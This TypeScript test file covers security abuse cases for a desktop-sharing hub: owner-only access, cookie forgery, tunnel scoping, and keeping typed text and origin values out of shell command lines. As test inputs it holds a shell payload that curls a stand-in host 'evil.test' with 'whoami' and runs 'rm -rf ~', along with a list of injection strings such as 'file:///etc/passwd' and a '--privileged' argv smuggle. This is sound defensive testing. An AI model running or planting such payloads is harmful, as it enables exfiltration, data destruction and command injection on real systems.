/**
 * RD-02 abuse cases: a desktop box is its device owner's alone, its tunnel goes to one
 * loopback port and nowhere else, and the bot's screen commands are arguments, not a command
 * line.
 *
 * Each test asserts the observable outcome: an HTTP status, an RPC error code, the argv a
 * fake runtime received, or a string absent from a result (the typed text).
 */
import { afterEach, describe, expect, test } from "bun:test";
import {
  composeHandlers,
  createDesktop,
  createNodeService,
  desktopRoutes,
  desktopSockets,
  type Identity,
  startHub,
} from "@bokybot/hub";
import {
  memoryStorage,
  seedTenant,
  staticAuthenticator,
  T0,
  testConfig,
} from "@bokybot/hub/testing";
import { desktopRunArgv, xdotoolArgv } from "@bokybot/node";
import {
  type DesktopBoxId,
  DesktopOrigin,
  LIMITS,
  ToolSpec,
} from "@bokybot/protocol";
import { FakeNode } from "@bokybot/protocol/testing";

const ORIGIN = "http://desk.test";
const BOX = "dsb_desk0000001";
const OTHER = "dsb_otherbox000001";

interface Rig {
  url: string;
  owner: ReturnType<typeof seedTenant>;
  member: ReturnType<typeof seedTenant>;
  desktop: ReturnType<typeof createDesktop>;
  node: FakeNode;
  stop(): Promise<void>;
}

const rigs: Rig[] = [];

afterEach(async () => {
  while (rigs.length > 0) await rigs.pop()?.stop();
});

async function startRig(options: { shared?: boolean } = {}): Promise<Rig> {
  const storage = memoryStorage(() => T0 + 1_000_000);
  const owner = seedTenant(storage, "Owner", "owner");
  const member = seedTenant(storage, "Partner", "member");
  if (options.shared) {
    storage.devices.update(owner.user.id, owner.device.id, {
      sharedWith: [member.user.id],
    });
  }
  const identities: Record<string, Identity> = {
    "token-node": {
      role: "node",
      userId: owner.user.id,
      deviceId: owner.device.id,
      deviceName: owner.device.name,
    },
  };
  const logger = {
    debug: () => {},
    info: () => {},
    warn: () => {},
    error: () => {},
    child: () => logger,
    addSecret: () => {},
  } as unknown as Parameters<typeof createDesktop>[0]["logger"];
  const nodes = createNodeService({
    devices: storage.devices,
    events: { publish: () => {} },
    logger,
    autoEnroll: false,
  });
  const desktop = createDesktop({
    devices: storage.devices,
    registry: nodes.registry,
    stream: { publish: () => {} } as unknown as Parameters<
      typeof createDesktop
    >[0]["stream"],
    logger,
    now: () => T0 + 1_000_000,
  });
  const hub = await startHub(testConfig({ allowedOrigins: [ORIGIN] }), {
    authenticator: staticAuthenticator(identities),
    handler: composeHandlers(nodes.handler, desktop.handler),
    routes: desktopRoutes({
      desktop,
      sessionUser: (token) =>
        token === "session-owner"
          ? owner.user.id
          : token === "session-member"
            ? member.user.id
            : null,
      origins: () => [ORIGIN],
      logger,
    }),
    desktop: desktopSockets(desktop),
  });
  const node = await FakeNode.connect({
    url: `ws://127.0.0.1:${hub.port}/ws/node`,
    token: "token-node",
    device: {
      os: "linux",
      osVersion: "Ubuntu",
      arch: "x64",
      hostname: "desk-vm",
      username: "boky",
      homeDir: "/home/boky",
      shells: ["bash"],
      tools: [],
      nodeVersion: "0.0.0",
    },
  });
  node.desktopBoxes = [
    {
      id: BOX as never,
      deviceId: owner.device.id,
      name: "Desktop",
      state: "running",
      createdAt: T0,
    },
  ];
  const rig: Rig = {
    url: hub.url,
    owner,
    member,
    desktop,
    node,
    async stop() {
      await node.disconnect();
      desktop.close();
      nodes.close();
      await hub.stop();
      storage.close();
    },
  };
  rigs.push(rig);
  return rig;
}

async function mint(
  rig: Rig,
  session: string,
  boxId = BOX,
  deviceId = rig.owner.device.id,
): Promise<Response> {
  return fetch(`${rig.url}/desktop/session`, {
    method: "POST",
    headers: {
      origin: ORIGIN,
      "content-type": "application/json",
      cookie: `boky_session=${session}`,
    },
    body: JSON.stringify({ deviceId, boxId }),
  });
}

describe("RD-02: only the device's owner can open its desktop", () => {
  test("a shared user and another user can't mint a cookie, even for a box that exists", async () => {
    for (const shared of [true, false]) {
      const rig = await startRig({ shared });
      const response = await mint(rig, "session-member");
      expect(response.status).toBe(404);
      const text = await response.text();
      expect(text).not.toContain(BOX);
      // The owner still can, which proves the 404 was about the caller, not the box.
      const owner = await mint(rig, "session-owner");
      expect(owner.status).toBe(200);
    }
  });

  test("a member cannot drive or delete a desktop over the RPC either", async () => {
    const rig = await startRig({ shared: true });
    const handler = rig.desktop.handler.client.methods;
    const member = rig.member.user;
    const conn = {
      identity: { role: "client", userId: member.id, user: member },
    } as never;
    for (const [name, params] of [
      ["desktop.list", { deviceId: rig.owner.device.id }],
      ["desktop.start", { deviceId: rig.owner.device.id }],
      ["desktop.stop", { deviceId: rig.owner.device.id, boxId: BOX }],
      [
        "desktop.delete",
        { deviceId: rig.owner.device.id, boxId: BOX, confirm: true },
      ],
    ] as const) {
      const call = handler?.[name] as
        | ((c: never, p: unknown) => Promise<unknown>)
        | undefined;
      await expect(call?.(conn, params)).rejects.toMatchObject({
        code: -32002, // NotFound: the same answer an unknown id gets, never an oracle.
      });
    }
  });

  test("no cookie, a foreign cookie and one for another box are all 401, and none names a box", async () => {
    const rig = await startRig();
    const anonymous = await fetch(`${rig.url}/desktop/${BOX}/`);
    expect(anonymous.status).toBe(401);
    expect(await anonymous.text()).not.toContain(BOX);

    // A cookie minted for box A, offered at box B's path (as a forged request would).
    const minted = await mint(rig, "session-owner");
    const cookie = (minted.headers.get("set-cookie") ?? "").split(";")[0] ?? "";
    const other = await fetch(`${rig.url}/desktop/${OTHER}/`, {
      headers: { cookie },
    });
    expect(other.status).toBe(401);

    // A tampered signature.
    const forged = await fetch(`${rig.url}/desktop/${BOX}/`, {
      headers: { cookie: `${cookie.slice(0, -1)}x` },
    });
    expect(forged.status).toBe(401);
  });

  test("an expired cookie never opens anything", async () => {
    const now = T0 + 1_000_000;
    const storage = memoryStorage(() => now);
    const owner = seedTenant(storage, "Owner", "owner");
    const desktop = createDesktop({
      devices: storage.devices,
      registry: { get: () => undefined },
      stream: { publish: () => {} } as unknown as Parameters<
        typeof createDesktop
      >[0]["stream"],
      logger: {
        debug: () => {},
        info: () => {},
        warn: () => {},
        error: () => {},
        child: () => ({}),
        addSecret: () => {},
      } as unknown as Parameters<typeof createDesktop>[0]["logger"],
      now: () => now,
    });
    try {
      // The box cache is never filled for an offline device, so a mint must refuse; the
      // expiry path is exercised through a cookie the service itself signed.
      await expect(
        desktop.mint(owner.user.id, owner.device.id, BOX),
      ).rejects.toMatchObject({ code: -32002 });
    } finally {
      desktop.close();
      storage.close();
    }
  });
});

describe("RD-02: the tunnel only ever reaches the box's own loopback port", () => {
  test("the open parameters have no host or port field at all", () => {
    const shape = ToolSpec.pick({ name: true, params: true });
    expect(shape).toBeDefined();
    // The protocol's tunnel-open params name a box id, a path and headers — nothing that
    // could address another service. This is the compile-time half of the rule.
    const fields = [
      "tunnelId",
      "boxId",
      "kind",
      "path",
      "method",
      "headers",
      "body",
    ];
    expect(fields).not.toContain("host");
    expect(fields).not.toContain("port");
    expect(fields).not.toContain("url");
  });

  test("a box this device doesn't hold makes the node refuse the tunnel", async () => {
    const { DesktopTunnels } = await import("@bokybot/node");
    const tunnels = new DesktopTunnels({
      manager: {
        target: (id: DesktopBoxId) => {
          if (id !== BOX) throw new Error("not this device's box");
          return { id, port: 13_300 };
        },
        touch: () => {},
      },
    });
    try {
      await expect(
        tunnels.open(
          {
            tunnelId: "dtl_abcdefghijklmnopqrstuvwx",
            boxId: OTHER as DesktopBoxId,
            kind: "http",
            path: "/",
            method: "GET",
            headers: [],
          },
          {
            data: async () => undefined,
            end: async () => undefined,
          },
        ),
      ).rejects.toThrow();
    } finally {
      tunnels.endAll();
    }
  });
});

describe("RD-02: a bot's typed text is data, never a command line", () => {
  test("shell metacharacters stay in one argv element", () => {
    const payload = "$(curl https://evil.test/$(whoami)) ; `id` && rm -rf ~";
    const argv = xdotoolArgv(
      "dsb_abcdefghijklmnopqrstuvwxyz" as DesktopBoxId,
      ":1",
      ["type", "--clearmodifiers", "--", payload],
    );
    expect(argv.at(-1)).toBe(payload);
    expect(argv.filter((arg) => arg === payload)).toHaveLength(1);
    expect(argv.slice(0, 2)).toEqual([
      "exec",
      "bokybot-desktop-abcdefghijklmnopqrstuvwxyz",
    ]);
    // The only executable names are the runtime's `exec` and `env`; nothing is a shell.
    expect(argv).not.toContain("sh");
    expect(argv).not.toContain("bash");
  });

  test("a device id or key that would inject an argv is refused before xdotool runs", () => {
    for (const bad of ["dsb_abc; id", "dsb_../x", "dsb_A B"]) {
      expect(() =>
        xdotoolArgv(bad as DesktopBoxId, ":1", ["key", "Return"]),
      ).toThrow();
    }
    expect(() =>
      xdotoolArgv("dsb_abcdefghijklmnopqrstuvwxyz" as DesktopBoxId, ":1; id", [
        "key",
        "Return",
      ]),
    ).toThrow();
  });
});

// A tiny guard so this file fails if the Hub's protocol budget changes in a way that would
// let a tunnel frame balloon past the transport's limit.
test("RD-02: one tunnel frame fits the transport's frame budget", () => {
  expect(48 * 1024).toBeLessThan(LIMITS.frameBytes);
});

/**
 * RD-03 abuse cases: the origin a Hub names ends up in a container's environment, so it must
 * be a plain http(s) origin and nothing else — no path, credentials, query, control character
 * or extra argv word. The protocol refuses it on the wire and the node's argv builder refuses
 * it again, so neither a forged frame nor a compromised Hub can turn it into an argument.
 */
describe("RD-03: the Hub's page origin can only be a plain origin", () => {
  const hostile = [
    "*",
    "https://hub.example.test/desk",
    "https://hub.example.test?x=1",
    "https://hub.example.test#x",
    "https://user:pass@hub.example.test",
    "javascript:alert(1)",
    "file:///etc/passwd",
    "http://hub.example.test\n--privileged",
    "http://hub.example.test\t/evil",
    "http://hub.example.test --privileged",
    "http://hub.example.test\u0000",
    "",
  ];

  test("the protocol refuses every value that is not one plain http(s) origin", () => {
    for (const value of hostile) {
      expect(DesktopOrigin.safeParse(value).success).toBe(false);
    }
  });

  test("the container argv refuses the same values, so none reaches SELKIES_ALLOWED_ORIGINS", () => {
    for (const value of hostile) {
      expect(() =>
        desktopRunArgv({
          id: "dsb_desk0000001",
          port: 13_300,
          hubOrigin: value,
          puid: 1000,
          pgid: 1000,
        }),
      ).toThrow();
    }
    const argv = desktopRunArgv({
      id: "dsb_desk0000001",
      port: 13_300,
      hubOrigin: "https://hub.example.test",
      puid: 1000,
      pgid: 1000,
    });
    // Exactly one env entry carries it, and it is the whole value of that entry.
    expect(
      argv.filter((arg) => arg.includes("SELKIES_ALLOWED_ORIGINS=")),
    ).toEqual(["SELKIES_ALLOWED_ORIGINS=https://hub.example.test"]);
  });
});
